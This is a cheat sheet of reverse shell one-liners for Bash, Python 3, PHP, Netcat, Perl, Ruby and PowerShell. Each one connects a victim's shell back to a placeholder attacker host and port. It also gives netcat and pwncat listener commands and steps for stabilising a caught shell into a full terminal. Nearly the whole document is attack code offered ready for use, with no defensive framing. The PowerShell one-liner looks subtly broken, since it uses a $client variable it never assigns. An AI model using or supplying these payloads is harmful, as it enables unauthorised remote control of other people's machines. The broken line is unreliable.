# Reverse Shell One-Liners

Replace `ATTACKER_IP` and `PORT` before use.
Set up listener first: `nc -lvnp PORT`

---

## Bash
```bash
bash -i >& /dev/tcp/ATTACKER_IP/PORT 0>&1
bash -c 'bash -i >& /dev/tcp/ATTACKER_IP/PORT 0>&1'
0<&196;exec 196<>/dev/tcp/ATTACKER_IP/PORT; sh <&196 >&196 2>&196
```

## Python 3
```python
python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("ATTACKER_IP",PORT));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/sh","-i"])'
```

## PHP
```php
php -r '$s=fsockopen("ATTACKER_IP",PORT);exec("/bin/sh -i <&3 >&3 2>&3");'
php -r '$s=fsockopen("ATTACKER_IP",PORT);$proc=proc_open("/bin/sh",array(0=>$s,1=>$s,2=>$s),$pipes);'
```

## Netcat
```bash
nc -e /bin/sh ATTACKER_IP PORT
nc -e cmd.exe ATTACKER_IP PORT                    # Windows
rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc ATTACKER_IP PORT >/tmp/f
```

## Perl
```perl
perl -e 'use Socket;$i="ATTACKER_IP";$p=PORT;socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/sh -i");};'
```

## Ruby
```ruby
ruby -rsocket -e'f=TCPSocket.open("ATTACKER_IP",PORT).to_i;exec sprintf("/bin/sh -i <&%d >&%d 2>&%d",f,f,f)'
```

## PowerShell (Windows)
```powershell
powershell -NoP -NonI -W Hidden -Exec Bypass -Command New-Object System.Net.Sockets.TCPClient("ATTACKER_IP",PORT);$stream=$client.GetStream();[byte[]]$bytes=0..65535|%{0};while(($i=$stream.Read($bytes,0,$bytes.Length)) -ne 0){;$data=(New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0,$i);$sendback=(iex $data 2>&1|Out-String);$sendback2=$sendback+"PS "+(pwd).Path+"> ";$sendbyte=([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()
```

---

## Shell Stabilisation (after catching raw shell)
```bash
# Step 1: Spawn PTY
python3 -c 'import pty;pty.spawn("/bin/bash")'

# Step 2: Background shell
Ctrl+Z

# Step 3: Fix terminal
stty raw -echo; fg

# Step 4: Set terminal type
export TERM=xterm

# Step 5: Fix dimensions
stty rows 40 cols 200
```

---

## Listener Options
```bash
nc -lvnp 4444                    # basic
rlwrap nc -lvnp 4444             # with arrow keys
pwncat-cs -lp 4444               # pwncat (auto-stabilise + post-ex)
```
